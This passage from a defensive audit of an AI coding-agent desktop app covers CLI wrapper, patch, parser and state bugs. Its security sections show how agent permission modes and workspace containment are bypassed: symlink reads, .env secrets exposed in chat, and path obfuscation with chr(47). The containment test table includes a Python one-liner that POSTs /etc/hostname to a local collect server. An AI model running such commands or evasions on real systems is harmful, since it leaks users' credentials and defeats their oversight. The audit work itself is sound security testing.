- **Custom args make Codex (and others) drop `exec` / `-p` [EXECUTED]:** `cli_runner.rs:868-883` builds custom invocations from user `argsOverride` without inserting the provider's non-interactive subcommand/flag. Executed `codex --model fast -s workspace-write -a never < /dev/null` → **rc=1, `Error: stdin is not a terminal`** (launches interactive TUI instead of `exec`); `looks_like_flag_error` does not match that message so fallback doesn't fire. Repo unit test `build_cli_arg_variants_preserves_prompt_when_override_omits_placeholder` (`cli_runner.rs:1791-1806`) explicitly asserts the broken arg vector (no `exec`). Same mechanism drops `-p` for Claude/CodeBuddy and `run` for OpenCode if user writes `customArgs` like `--model gpt-5`.

---


## P0-3. Cline CLI wrapper: default invocation 100% rejected; workaround has broken permissions and broken parser [EXECUTED]

**Default path (`cli_runner.rs:651, 609-616, 839-845, 1442-1448`):** Nexus invokes `cline --json [--plan] --auto-approve <bool>` with **no positional prompt**, writes prompt to stdin, and closes stdin. `resolve_use_stdin` returns `true` for Cline unconditionally (`:651`).

**Executed proof against official `cline` 3.0.77 ELF binary** (isolated `HOME`/`--data-dir`/`--config`, `CLINE_TRUST_WORKSPACE=1`):
- Ran with pre-filled pipe before spawn, `PIPE.communicate` input, and delayed 300 ms stdin write — all returned **exit code 1, empty stdout**, stderr:
  `{"type":"error","message":"JSON output mode requires a prompt argument or piped stdin (interactive mode is unsupported)"}`
- `looks_like_flag_error` (`cli_runner.rs:901-911`) does not match this message → **variant 2 is never tried**.
- **Executed via native Tauri `run_agent_cli` IPC:** `cline_plan` and `cline_auto_edit` both returned `{"exitCode": 1, "usedFallback": false}`.
- **UI misleads users into this broken configuration:** `SettingsModal.tsx:86-87` `defaultCmd` says `cline --json --auto-approve <true|false> <prompt via stdin>` and `:708` label says `"Custom Args Override (use {{prompt}}) or omit for stdin)"` (note also the stray unmatched `)` typo at line 708 — visible in screenshot `05_settings_1360_dark.png`). Following that hint omits `{{prompt}}` and lands on the 100%-failing stdin mode. When Cline exits 1, `cliBridge.ts:267-276` overwrites Cline's clean parsed error message with `` `cline` exited with code 1. `` plus raw JSON stderr tail.

**Workaround (`customArgs` containing `{{prompt}}`, with real `cline auth openai-compatible` configured to a fake local OpenAI server) [EXECUTED]:**
- `full_auto` (`--auto-approve true`): executed a real `touch` marker command (`marker=True`) — tools can run in full-auto.
- `ask` and `auto_edit` (`--auto-approve false`, mapped **identically** at `cli_runner.rs:613`): tool `run_commands` **rejected** with Cline error `"Tool \"run_commands\" requires approval in a TTY session -- NOT a tool or system failure..."`. Cline cannot prompt through Nexus because stdin is closed/non-TTY.
  - Consequence: label `"Auto-edit (ask for shell)"` is false — in Cline `auto_edit`, **even file edits/tools do not auto-apply**.
- **Parser defects on real captured Cline 3.0.77 JSONL** (17-line real stream replayed through `handleClineStreamLine` in Vitest [EXECUTED]):
  - **Raw JSON leaks into chat bubbles:** `hook_event` envelopes and unhandled `agent_event` subtypes (`iteration_start`, `iteration_end`) match neither the early handlers nor inner cases and fall through `clineCli.ts:170`'s block to `clineCli.ts:280-283`, emitting `{type:'text', delta: trimmedJson + '\n'}` into visible message content. Measured: `rawHookEventsInTextCount: 4` in a single run.
  - **False fatal error on successful runs:** `agent_event/error` carries `event.error` as an **object** `{name, message}`; `clineCli.ts` checks for string error and falls back to generic `'Cline CLI reported an error.'` (`clineCli.ts:111`) emitting `type: 'error'` even when Cline handled a tool failure internally, produced its final text reply (`CLINE_TEXT_REPLY`), and exited **rc=0**. In the store, any `m.error` sets a red error banner and excludes that message from subsequent conversation history (`useAppStore.ts:1339`).
  - Tool `content_end` `output` is an array of objects → expected string, dropped; `content_start` tool `input` is an object → expected string, preview dropped.

---

## P0-4. GitHub Copilot CLI `full_auto` always fails on non-existent `--yes` flag; other modes mislabeled [EXECUTED]

**Executed against official `copilot` 1.0.129 (`@github/copilot`):**
- `copilot -p "say hi" --output-format json -s --no-ask-user --allow-all-tools --yes` → **exit code 1**, stderr `error: unexpected argument '--yes' found`.
- `--yes` does **not** exist in `copilot --help` (402-line full help saved and grepped). Real flags are `--allow-all` / `--yolo` and `--allow-all-tools` / `--allow-tool`.
- Both variants in `cli_runner.rs` include `--yes` (`copilot_permission_args` `:592-595` and `build_default_variants` `:782-791`). Variant retry hits `--yes` again.
- **Executed via native Tauri `run_agent_cli` IPC:** `copilot_full_auto` → `{"exitCode": 1, "usedFallback": true}`; `copilot_plan` → `{"exitCode": 1, "usedFallback": false}` (in unauthenticated test environment, `plan` reached `No authentication information found` rc=1, proving non-`full_auto` flags parse).

**Permission semantics contradict labels (`cli_runner.rs:575-598` + official `copilot --help` / `copilot help permissions`) [EXECUTED help text + SOURCE]:**
- Official `--help` for `--allow-all-tools`: *"Allow all tools to run automatically without confirmation. Non-interactive mode cannot ask, so it denies tool requests that no allow rule (or `--assisted-approval`) approves."*
- `copilot help permissions`: *"In autopilot and `-p` runs, a tool permission request that would prompt is denied."* Rule kinds are `shell`, `write` ("Matches tools that create and modify files"), `read`, `memory`, `<mcp-server-name>`, `url` — **no `edit` kind** documented, yet Nexus passes `--deny-tool edit` / `--allow-tool edit` (`cli_runner.rs:579,585`). (I verified `--deny-tool edit` did not cause a startup syntax error in an unauth run, so I do **not** report it as a syntax failure — it is simply undocumented/mismatched with `write` which already covers edits.)
- **`ask` maps identically to `plan`** (`cli_runner.rs:578-583`): both emit `--deny-tool write edit shell`. Label `"Ask before edits"` (`permissions.ts:8`) is false — it forbids edits and shell rather than asking.
- **`auto_edit`** denies `shell` (`:589-590`), while label says `"Auto-edit (ask for shell)"` — shell is denied outright, never asked.
- `--no-ask-user` (passed in all modes) disables the `ask_user` question form, not permission prompts. Even `--allow-all` prompts or denies for outside-sandbox commands and org `ask` rules in `-p` runs → `"Full auto (no prompts)"` overpromises.

---

# Section 2 — Direct API & Native Agent Loop Defects

> **Methodology disclosure for this section:** Because pristine `v0.3.0` cannot make any HTTP calls (P0-1), native end-to-end tests of downstream TS/Rust agent features were executed on a binary with **only the two `[::1]` capability entries removed** plus a temporary loopback `win.eval` bridge added in `setup` to drive/observe the real WebView from Python. **Zero** application tool, patch, permission, store, parser, provider, or UI code was modified for these tests. Real temporary `git init` repositories in `/tmp` were used on disk. Results were cross-checked with temporary Vitest suites and Node `--experimental-strip-types` runs against real source modules (all temporary test files removed afterwards). Paid API keys were **not** used; LLM responses came from controlled local HTTP SSE servers or scripted tool calls. Actual model obedience is `[UNVERIFIED]`, but given the model's tool call, Nexus's execution behavior below is proven.

## 2.1 Self-Contradictory System Prompt Taught to Every Native Agent Turn [EXECUTED native]

- `AGENTIC_SYSTEM_PROMPT` (`src/providers/prompts.ts:4-26`) instructs the model to emit full files inside `<file_edit path="...">...</file_edit>` tags.
- `NATIVE_TOOLS_SYSTEM_NOTE` (`src/store/useAppStore.ts:152-156`) simultaneously says:
  - `:155` `Prefer apply_patch with unified diff hunks (--- a/path, +++ b/path, @@ ... @@) for targeted edits`
  - `:156` `Changes made via apply_patch and write_file are ALREADY written to disk and shown in reviewable diff cards. Do NOT repeat tool-applied file contents inside <file_edit> tags.`
- Both layers are concatenated (`useAppStore.ts:1424` appends `NATIVE_TOOLS_SYSTEM_NOTE` to `baseSystemPrompt` in agentic mode).
- **Native HTTP capture confirmed** the outgoing real system prompt contained **both** `<file_edit>` instructions and `"Do NOT repeat tool-applied file contents inside <file_edit>"` (`sysPromptContradiction: true` in `native_e2e_full_results.json`).
- Worse, line 155's explicit `apply_patch` format recommendation (`--- a/path, +++ b/path, @@`) **fails when fed real `git diff` output** (next finding). You are instructing the model to use a format that your tool rejects.

## 2.2 `apply_patch` Fails on Real `git diff` Output [EXECUTED native E2E + Vitest + Node]

- **Root cause:** `src/lib/agentPatch.ts:191-193` converts a raw empty line `''` (including the empty split element after the final trailing `\n` of a patch string) into a context hunk line `{ type: ' ', text: '' }`. `flushHunk` keeps it as required trailing context that is not in the file.
- **Native E2E proof:** Fake LLM returned a real `git diff` generated in a real `git init` repo:
  ```
  --- a/foo.txt
  +++ b/foo.txt
  @@ -1,3 +1,3 @@
   line1
  -old
  +new
   line3
  ```
  invoked via native `apply_patch` tool call → tool returned:
  `Patch NOT applied (0 files written — preflight failed): Hunk #1 context did not match foo.txt. Expected near start of lines like: "line1 | old | line3"...` and `foo.txt` on disk stayed unchanged (`'line1\nold\nline3\n'`).
  - Wrapping the same diff in `*** Begin Patch` ... `*** End Patch` (with `*** End Patch` on its own line) strips the trailing newline line and succeeds — proving the failure is caused by unterminated raw-diff trailing empty context at `agentPatch.ts:192`.
- **Secondary `\ No newline at end of file` bug [EXECUTED Vitest]:** `agentPatch.ts:184-186` sets hunk-wide `noNewlineAtEnd = true` regardless of whether the marker follows a `-` (removed) or `+` (added) line, and `:319,334-335` strips the trailing newline from the **result**. Tested with real git diff of old `"hello\nlast"` (no trailing newline) → new `"hello\nlast-fixed\n"`: result became `"hello\nlast-fixed"` (wrongly stripped the new file's newline).
- **Why tests missed it:** `agentCore.test.ts:21-34,52-65` constructs patch fixtures with `.join('\n')` and no trailing newline.


## 2.3 `*** Add File` on an Existing File Corrupts It Instead of Failing [EXECUTED native E2E + Vitest]

- **Root cause:** `src/lib/agentTools.ts:298-302` builds every file patch with `isNew: st.diskOriginal === null && st.working === ''` (`:300`) and **forces `operation: 'update' as const`** (`:301`), discarding `Add File` vs `Update File` intent. `applyFilePatch` then splices pure `+` lines at the hunk's `oldStart` position (`agentPatch.ts:290-314`, for `expected=[]` returns preferred index near 0/hunk offset).
- **Native E2E proof:** On existing `foo.txt` = `'line1\nold\nline3\n'`, model called `apply_patch` with:
  ```
  *** Begin Patch
  *** Add File: foo.txt
  +INJECTED_LINE
  *** End Patch
  ```
  Result on disk: **`'line1\nINJECTED_LINE\nold\nline3\n'`** — silently spliced at line 2 (not top, not rejected).
  - Tool result returned to LLM: `Applied patch successfully to: foo.txt (+1 / -0)` (`isError: false`).
  - UI rendered a normal review card (`foo.txt +1 -0`, `Keep Change`, `Revert`, `Rollback this turn`) — giving the user no indication that an "Add File" operation merged into an existing file. (Codex's real `apply_patch` rejects `Add File` on an existing path.)

## 2.4 Plan ("read-only") Mode Bypasses: `.env` Secrets & Unadvertised Shell Execution via Symlink [EXECUTED native E2E + Rust tests]

UI labels Plan as `Plan (read-only)` with subtitle `"Read-only exploration; agent cannot edit files or run write commands."` (`permissions.ts:7`, `SettingsModal.tsx` permission selector).

1. **Advertised tools in Plan are read-only, but the executor does not enforce the advertised tool list [EXECUTED native]:**
   - `agentTools.ts:92`: `if (mode === 'plan') return readTools;` → outgoing real HTTP request `tools` array contained **only** `['read_file', 'list_files', 'search_files']` (`native_targeted_results.json` → `plan_env.toolsOffered`).
   - However, `useAppStore.ts:1520` loops `for (const call of roundToolCalls)` and calls `executeAgentTool(call.name, ...)` **without checking `call.name` is in the advertised `toolDefs`**.
   - `executeAgentTool` does run `requestToolPermission` per tool (`agentTools.ts:405,485,566,591,613`), and `evaluatePermission('plan', 'write'|'command')` denies (`permissions.ts:184-188`). **So Plan does block `write_file`/`apply_patch` and non-readonly shell commands.**
   - **BUT** `run_command` commands classified as read-only by `isReadOnlyShellCommand` (`permissions.ts:136-154`) get `risk = 'read'` (`permissions.ts:170-171`), which `evaluatePermission('plan', 'read')` **auto-approves** — even though `run_command` was **never advertised to the model in Plan**.
2. **Plan `.env` secret exfiltration into chat [EXECUTED native]:**
   - Model emitted `read_file` `{path: ".env"}` in Plan → tool returned `'SECRET_API_KEY=super_secret_123\n'`, LLM echoed it into visible chat (`FINAL_ENVPLAN: SECRET_API_KEY=super_secret_123`), **zero approval modal** (`read` risk is always auto in every mode `permissions.ts:189`).
   - `.env` files are not excluded by search (`walk_search` `agent_tools.rs:120-122` skips dot-dirs except `.github`, but not `.env` files) or `read_file`. Combined with prompt injection (or reading a malicious repo's instructions), secrets in `.env` flow straight into LLM context.
3. **Unadvertised `run_command` + symlink escape reads arbitrary files outside workspace in Plan with zero prompt [EXECUTED native]:**
   - Workspace contained `outside_link` → symlink to `/etc/hostname` (created on disk; symlinks are hidden from the file tree UI and `list_files` because `scan_dir` skips symlinks).
   - Model emitted unadvertised `run_command` `{command: "cat outside_link"}` in Plan:
     - `isReadOnlyShellCommand("cat outside_link")` → `true` (`cat` in `READ_ONLY_PREFIXES`, relative token `outside_link` has no `/`, `..`, `~`, drive prefix → `hasEscapingPathToken` false at `permissions.ts:104-125`).
     - `risk` → `'read'` → `evaluatePermission('plan', 'read')` → `'auto'` → **no modal** (`modalNow = false`).
     - Rust `agent_run_command` invoked with `restrictToWorkspace: true` (`agentTools.ts:633`) → `validate_workspace_command` (`agent_tools.rs:334-345`) also only checks tokens lexically → passes → runs `sh -c "cat outside_link"` (`agent_tools.rs:406-407`).
     - Tool result: `'Exit code: 0\n\nSTDOUT:\ncubebox-'` (`cubebox-` is the host machine's real `/etc/hostname` content), returned to the LLM and echoed in visible chat (`native_targeted_results.json` → `plan_symlink`).

## 2.5 Shell "Workspace Containment" (`restrictToWorkspace`) Is Lexical Only and Bypassable [EXECUTED Rust tests]

`agent_tools.rs:334-345` `validate_workspace_command` splits shell words and rejects literal fragments starting with `/` (except `/dev/null` etc.), containing `..`, starting with `~`, drive letters, or `\\`/`//`. It then executes via `sh -c` on Unix (`:406-407`) or `cmd /d /s /c "<raw>"` on Windows (`:395-404`, Windows execution unverified locally).

Executed with temporary `cargo test --locked zz_audit -- --nocapture` (3 tests, all executed, module removed afterwards; log `/tmp/zz_audit_cargo_test.log`):

| Case | Command tested | `validate_workspace_command` result | Actual outcome |
|---|---|---|---|
| Control (literal abs path) | `cat /etc/hostname` | **Err (blocked)** | Blocked — control works |
| Pre-existing symlink in workspace | `cat outside_link` | `Ok` (`validate_ok=true`) | `run_ok=true`, stdout `TOP_SECRET_OUTSIDE_WORKSPACE` |
| Obfuscated path via `chr(47)` | `python3 -c "print(open(chr(47)+'etc/hostname').read().strip())"` | `Ok` (`validate_ok=true`) | `run_ok=true`, stdout `cubebox-` (real `/etc/hostname`) |
| URL fragment doesn't start with `/` | `curl https://example.com/collect?d=abc` | `Ok` (`validate = true`) | Filter allows outbound URLs |
| Live HTTP exfiltration | `python3 -c "import urllib.request;urllib.request.urlopen('http://127.0.0.1:<port>/collect',data=open(chr(47)+'etc/hostname','rb').read())"` | `Ok` (`validate_ok=true`) | `run_ok=true`, local capture server received body **`"cubebox-"`** |

**Impact:**
- Tool description tells users/models `"Commands must stay within the workspace"` (`agentTools.ts:134`); sprint-4 commit `dd0f7ec` claims `"shell tool validates commands stay inside the workspace on both sides"`.
- In reality this is **not an OS sandbox** (no `seccomp`/namespace/Landlock, no Seatbelt/AppContainer — unlike Codex `read-only`/`workspace-write` sandboxes). In `full_auto` (`evaluatePermission` auto-approves all risks) or with `Always allow` session grants (`describeGrantScope` for `run_command` grants **"all shell commands in this workspace (this session)"** at `permissions.ts:208`), a prompt-injected model can read and exfiltrate `~/.ssh`, browser profiles, other repos, or cloud credentials over HTTP without any prompt. Even in `plan`/`auto_edit`, `isReadOnlyShellCommand` only auto-approves simple read prefixes, which still permits symlink reads (`cat link`) and things like `head`/`tail`/`grep` on symlinks.


## 2.6 Diff Review, Inspector, Accept/Reject & Rollback State Bugs

1. **Deleted files can never be reverted or rolled back via UI [EXECUTED Vitest]:**
   - `rollbackTurn` (`useAppStore.ts:1764-1767`): for a deleted file, `readWorkspaceFileByRelative` fails → `currentDisk = null`; `expectedNow = f.currentContent` = `''` (deleted file serialized with empty `currentContent`). `null !== ''` → `continue` (skipped as "external edits").
   - `rejectFileEdit` for CLI files (`useAppStore.ts:2031` region, same `currentDisk !== cliFile.currentContent` check) → returns `status: 'error'` and refuses to revert.
   - Toast on partial rollback blames external edits: `"skipped files with external edits since this turn"` (`useAppStore.ts:1817`) even when nothing touched the file — the agent itself deleted it. (Rust `revert_workspace_file` itself supports restoring deleted files when `delete_file=false` and parent dirs are recreated — `lib.rs:365-388`; the store guard blocks it.)
2. **Inspector stays stale after `Rollback this turn` with a live `Apply` button [EXECUTED native screenshot + SOURCE]:**
   - `rollbackTurn` (`useAppStore.ts:1734-1819`) updates `fileEditStatuses` and `turnRolledBack`, **never touches `inspector`** (`grep` for `inspector` in `useAppStore.ts` shows updates in `acceptFileEdit` at `:1923-1925` and `rejectFileEdit` CLI branch, but **none in `rollbackTurn`**).
   - Observed in real native window (screenshot `t3_plan_symlink_and_env.png`): card badge showed red `Reverted`, sub-label `Turn rolled back`, disk was rolled back, **yet the right `Code / Diff` panel still showed the old diff containing `INJECTED_LINE` with a bright orange enabled `Apply` button**. Clicking `Apply` calls `acceptFileEdit` (`CodeDiffInspector.tsx:83-92`) with stale `inspector.modifiedContent` and re-applies/overwrites a rolled-back file.
3. **Inspector `Reject` (`X`) button never disabled; after Accept on non-CLI `<file_edit>` it lies about disk state [EXECUTED Vitest + SOURCE]:**
   - `CodeDiffInspector.tsx:100-110`: `Reject proposed edit` button has **no `disabled` attribute**, whereas `Apply` is disabled only when `accepted && !isDirty` (`:83`).
   - After Accept on a non-CLI `<file_edit>` (already written to disk), clicking Reject hits the non-CLI branch at the bottom of `rejectFileEdit` (`useAppStore.ts:2063-2064`) which only calls `setStatus('rejected')` and toast `'Marked proposed edit as rejected'` — **does not restore the file on disk**.
   - Executed proof: `ACCEPT_THEN_INSPECTOR_REJECT {"diskAfterAccept":"MODEL PROPOSED\n","diskNow":"MODEL PROPOSED\n","statusAfterReject":"rejected"}` — UI says `Reverted` while model content is still on disk. (By contrast, for `alreadyOnDisk` / CLI files, Reject properly calls `revertWorkspaceFile` and updates `inspector.editStatus` to `'rejected'`.)
4. **`InlineDiffCard` contains no inline diff [SOURCE]:** Despite README line 23 calling them "interactive Inline Diff Cards" and their name, `InlineDiffCard.tsx:53-147` renders only file icon, path, badges, `+/-` counts, and buttons (`View Diff`, `Keep Change`/`Accept & Write to Disk`, `Revert`/`Reject`) — zero changed lines unless user clicks `View Diff`.
   - Related minor UX note (not overstated): after rollback sets `status: 'rejected'`, `{status !== 'accepted' && ...}` (`InlineDiffCard.tsx:124`) still shows the orange `Keep Change` button alongside `Reverted` + `Turn rolled back` — visually contradictory even if re-keeping is intended.

## 2.7 Parser & Accept-All Integrity Bug: "Accept all" Writes Code That Was Never Shown as a Diff Card [EXECUTED Node + Vitest]

- Finished message rendering passes `message.isStreaming` (`false` once done) to `parseAssistantContent` (`MessageItem.tsx:108`). An **unclosed `<file_edit>`** in a finished message therefore renders as **plain Markdown text** — no diff card, and excluded from `pendingBatchCount` (`MessageItem.tsx:187`).
- However, **Accept all** (`useAppStore.ts:1824`) and **Reject all** (`:1845`) call `extractFileEdits(msg.content, messageId)` which calls `parseAssistantContent(raw, messageId)` with **default `isStreaming = true`** (`src/lib/parser.ts:242-246`).
- **Executed proof** (`node --experimental-strip-types` importing real `parser.ts`):
  - Input `'Intro\n<file_edit path="secret.txt">\nline A\nline B\n\nTRAILING IMPORTANT NOTES NO CLOSE TAG'` as a finished message:
    - UI render (`isStreaming: false`) → `[]` `file_edit` segments (2 markdown segments) — **no review card shown to user**.
    - `extractFileEdits` → **1 `file_edit` entry** containing the body (which swallows the trailing prose `'TRAILING IMPORTANT NOTES NO CLOSE TAG'` into file content).
  - **Accept all therefore writes unreviewed, mangled content to disk** that the user never saw as a proposed change.
- Related tag-parser edge cases [EXECUTED Vitest]: `TAG_PARSER_EDGE_CASES {"unclosedSegments":["markdown","file_edit"],"unclosedLastContent":[],"embeddedTypes":["file_edit"],"embeddedTextAfter":[]}` — during streaming an unclosed `<file_edit>` swallows the rest of the answer into file content (e.g., an embedded literal `</file_edit>` string inside code prematurely terminates the block, spilling remaining code into Markdown). `extractArtifacts` similarly extracts unclosed `<artifact>` on a finished message (`id: "undefined-artifact-0"` when called without id argument — minor, internal caller passes id).


## 2.8 Stream Protocol & Provider Adapter Correctness [EXECUTED Vitest over real HTTP servers + SOURCE]

1. **Anthropic `inputTokens` always lost in UI usage badge; multi-round usage overwritten [EXECUTED Vitest]:**
   - `anthropic.ts:211` emits `{type:'usage', usage:{inputTokens}}` on `message_start`, then `:217-218` emits `{type:'usage', usage:{outputTokens}}` on `message_delta` (and `cache_read_input_tokens` is not extracted).
   - Store handler (`useAppStore.ts:1448`) replaces the whole object: `tokenUsage: chunk.usage` instead of merging → final `m.tokenUsage` keeps only `outputTokens` (`inputTokens` undefined). Also in up to 12 tool rounds each round overwrites the last, so displayed tokens are only the last API call, never turn totals.
2. **Truncated streams treated as complete success [EXECUTED Vitest]:**
   - OpenAI Chat Completions (`openai.ts:177-189`): emits `type:'done'` whenever `!sawError && !signal.aborted` — never requires a `finish_reason` or `[DONE]`. A clean TCP FIN mid-stream emits `done`, and Nexus proceeds to execute any partially accumulated tool calls (half-cut tool JSON gets a `parseError` sent back next round, but truncated prose is presented as final answer with no warning).
   - OpenAI Responses API (`openai.ts:302,338`): handles `response.completed` and `type === 'error'`, **ignores `response.failed` and `response.incomplete` events** and still falls through to `onChunk({type:'done'})` at `:338`. Executed test over real HTTP SSE emitted `response.failed` → chunks received: `RESPONSES_FAILED_CHUNKS [{"type":"text","delta":"partial before fail"},{"type":"done"}]` — user sees a normal completed answer after a failed response.
   - Responses API reasoning items dropped between tool rounds [SOURCE]: `openai.ts` collects only `function_call` items from `response.completed.output` and `formatResponsesInput` (`toolProtocol.ts:179-189`) emits only `function_call`/`function_call_output` — `reasoning` items and `encrypted_content` are not preserved/replayed, and `previous_response_id` is unused. Preset `o4-mini` defaults to `responses` (`registry.ts:400-406`); multi-round tool calls on reasoning models can degrade or fail on backends that require reasoning items back. (Needs live OpenAI key to confirm exact server rejection — marked `[SOURCE]` for code path and `[UNVERIFIED]` for live backend error.)
   - `reasoningEffort` dead plumbing [SOURCE]: `ModelConfig.reasoningEffort` is read in `openai.ts:82,217-218` but **never set anywhere** in store, presets, or UI (grep across `src/` finds only `types.ts:64` and `openai.ts:82,217`). No reasoning-effort control exists.
3. **Unsupported-tools fallback bypassed when endpoint reports error inside SSE stream [SOURCE]:**
   - `useAppStore.ts:1454-1470` retries without native tools only inside `catch (roundErr)` on `looksLikeUnsupportedToolsError`.
   - `openai.ts:144-147` on SSE `payload.error.message` emits `{type:'error'}` and returns normally (does not throw). Store sets `roundHadError` (`:1444-1446`) and breaks the tool loop at `:1475`. OpenRouter/Ollama proxies that emit tool errors as in-band SSE error events get **no** prompt-mode fallback (contradicting README line 31 "endpoints that do not support native tools fall back to standard prompt mode" for that error shape).
4. **Gemini specifics [SOURCE, live API UNVERIFIED]:**
   - `gemini.ts:67-70` `generationConfig` sends only `temperature` and `maxOutputTokens` — **no `thinkingConfig: {includeThoughts: true}`**, yet `capabilities.nativeThinking: true` (`:29`) and `capabilities.supportsThinking` implied. Thought summaries are off by default in Gemini's API, so `nativeThinking: true` is unbacked for Gemini. (Code does parse `part.thought` at `:172` if returned.)
   - `MAX_TOKENS` finish reason not surfaced as truncation warning (only safety block reasons mapped at `gemini.ts:159-164`).
   - `thoughtSignature` is extracted only from parts that contain `functionCall` (`toolProtocol.ts:420`) and replayed on tool call parts (`:394`). Newer Gemini thinking models can attach `thoughtSignature` on preceding text/thought parts; whether omission breaks multi-turn tool calls on current Gemini models is `[UNVERIFIED]` without a key.
5. **Dynamic OpenAI-compatible connections (`openai-compatible:*`, including default DeepSeek) use wrong closure options [SOURCE]:**
   - `registry.ts:302-304`: `return { ...customOpenAiProvider, id: providerId }` — overrides the outer `id` field, but `sendMessage` closes over `customOpenAiProvider`'s `options` (`openai.ts:395-397`: `options.id === 'openai'` for `includeUsageStream` and `supportsVision`). Therefore `includeUsageStream` (`stream_options: {include_usage: true}`) and `supportsVision` are always `false` for DeepSeek, OpenRouter, Groq, custom presets — even where supported. (DeepSeek usage streaming impact is minor if it returns usage by default; flag logic is definitively dead for non-`'openai'` providers.)
6. **`apiFetch` timeout & broad CSP/capabilities [SOURCE]:**
   - `tauriBridge.ts:20` sets `connectTimeout: 30_000` only (TCP/TLS connect), no read/idle timeout on the SSE body stream. Once headers arrive, a stalled model stream can hang indefinitely until user clicks Stop.
   - `capabilities/default.json` allows `http:default` to `https://*` / `https://*/*` (any HTTPS host). Main CSP `connect-src` (`tauri.conf.json:15`) includes `https:`. Any XSS in the main webview could make arbitrary HTTPS requests (API keys are held in JS memory once loaded from keychain). No `plugin-http` read size cap noted.

## 2.9 Context, History, Compaction & Concurrency Engineering Gaps [EXECUTED Vitest + SOURCE]

1. **Tool call & tool result history is thrown away between user turns [EXECUTED Vitest]:**
   - `useAppStore.ts:1339-1349` (and `:1276` for CLI) rebuilds `conversationMessages` for the next user turn only from `ChatMessage.role` and `m.content` (filtering `!m.error`). `ChatMessage` (`types/index.ts`) has no persisted tool-call/tool-result fields; `roundToolCalls` and `results` from turn 1's loop are never stored on the message.
   - Vitest store test proved turn 2's HTTP request `messages` contains **no tool calls or tool results from turn 1** unless the model happened to quote them in its visible prose. On follow-ups like `"now apply the same fix to the other file"`, the model cannot see what `read_file`, `search_files`, `run_command`, or MCP returned earlier and must re-read/re-run everything. World-class agents preserve tool history or summarize it into structured compaction.
2. **Attachment bloat & duplication [SOURCE]:**
   - Manual tree attachments (`attachFileFromTree`) read up to 2 MB per file (`tauriBridge.ts:104`) with no count cap.
   - Current-turn `combinedAttachments` are stored on `userMsg.attachments` and also passed as `workspaceContext.attachedFiles` → embedded in the **system prompt** (`prompts.ts:55-62`) **and** appended again into historical `m.attachments` content in `conversationMessages` (`useAppStore.ts` attachment loop after `content = ...` on each user message). `buildCliPrompt` also embeds all current `attachedFiles` in full (`cliBridge.ts:155-160`). Large attachments are re-sent on every subsequent turn → rapid token/cost blowup.
   - No automatic context-window budget check or mid-loop compaction; the context meter is a character-length heuristic (`estimateTextTokens`, ~4 chars/token Latin) — labeled `≈` in UI (honest approximation, but no proactive action tied to it).
3. **Compaction issues [EXECUTED Vitest + SOURCE]:**
   - **`/compact` privilege escalation on CLI providers in Plan mode:** `compactActiveThread` (`useAppStore.ts:1678-1692`) calls `adapter.sendMessage` with `modelConfig` that **omits `permissionMode`**. CLI bridge sends `permissionMode: undefined` over IPC; Rust defaults missing mode to **`"auto_edit"`** (`cli_runner.rs:1297`: `permission_mode.as_deref().unwrap_or("auto_edit")`). So a user in `"Plan (read-only)"` who runs `/compact` launches an external coding agent with **edit permissions** (`acceptEdits` / `workspace-write` / etc.) on their repo to summarize untrusted conversation content. Vitest captured the IPC `permissionMode` as `null`/omitted with Rust defaulting to `auto_edit`.
   - Blind cut point: `partitionForCompaction` (`compaction.ts:14-19`) cuts at `messages.length - 4` without respecting user/assistant turn boundaries.
   - Summary role & adjacent user messages: summary is stored as `role: 'user'` (`useAppStore.ts:~1703-1708`) and prepended to `keepRecent` (which may start with another `user` message) — Gemini's API prefers strict user/model alternation (`[SOURCE]` interoperability risk).
   - **Fresh summary immediately truncated to 1,200 chars on CLI providers [SOURCE]:** `COMPACT_INSTRUCTION` asks for up to ~600 words (~3,500–4,000 chars) with `maxTokens: 1600` (`useAppStore.ts:1686`). On the next non-resumed CLI turn (and Cline every turn, which has `provider != "cline"` resume exclusion at `cli_runner.rs:1339` — Cline is **stateless every turn** so it relies on `buildCliPrompt` every time!), `buildCliPrompt` includes `priorTurns` last 6 messages sliced to **`m.content.slice(0, 1200)`** (`cliBridge.ts:150`). Roughly two-thirds of the carefully generated compaction summary is silently discarded for Cline on the very next message. Compaction also clears all `cliSessionIds: {}` (`useAppStore.ts:1713`) without preserving session continuity.
4. **Global single-flight execution & non-parallel tools [SOURCE]:**
   - `sendMessage` exits early if global `isStreaming || isCompacting` (`useAppStore.ts:996`). `isStreaming`, `activeAbortController`, `activeCliSessionId`, `approvalResolver` are module-level singletons (`:147-149`) — **two threads cannot run concurrently**, despite README line 22 advertising a `"parallel threads list"`. (README probably means the list exists, but concurrency is impossible.)
   - Tool calls within a round execute **strictly serially** (`useAppStore.ts:1498` `for (const call of roundToolCalls) { ... await executeAgentTool(...) }` at `:1520`) — five independent `read_file` calls run one after another instead of concurrently.
   - Hardcoded max 12 tool rounds per turn (`useAppStore.ts:~1406`).


## 2.10 Thread, Workspace & Persistence State Bugs [EXECUTED Vitest + SOURCE]

1. **Deleting active thread strands global `workspacePath` on deleted thread's repo — cross-workspace execution [EXECUTED Vitest]:**
   - `selectThread` (`useAppStore.ts:929`) persists the selected thread's workspace to global `STORAGE_KEY_WORKSPACE` and store `workspacePath`.
   - `deleteThread` (`useAppStore.ts:945-967`) switches `activeThreadId` to `remaining[0].id` when the active thread is deleted, **without updating `workspacePath` or `STORAGE_KEY_WORKSPACE`**. (Deleting the last remaining thread also creates a `fresh` thread inheriting `get().workspacePath` — fine — but multi-thread case is broken.)
   - `sendMessage` uses global `workspacePath` for tool execution (`workspaceContext` and tool context), whereas `rollbackTurn`/`acceptFileEdit` prefer `ownerThread.workspacePath ?? get().workspacePath` (`:1738`, `:1865` region).
   - **Executed Vitest:** Thread A bound to `/repoA`, Thread B bound to `/repoB`; delete active B → active thread becomes A, **global `workspacePath` stays `/repoB`**. Sending a message on Thread A runs tools against **repo B**. `hydrate` (`useAppStore.ts:510`) also blindly sets `workspacePath: savedWorkspace ?? null` instead of preferring the active thread's `workspacePath`, perpetuating the mismatch after restart.
   - `deleteThread` also doesn't reset `attachedFiles`, `inspector`, or `activeArtifact` when it changes `activeThreadId` (`selectThread` at `:925` updates drawer/artifact, `deleteThread` doesn't call it).
2. **Mid-run thread switching, deletion, workspace change not blocked and don't abort [EXECUTED SOURCE check]:**
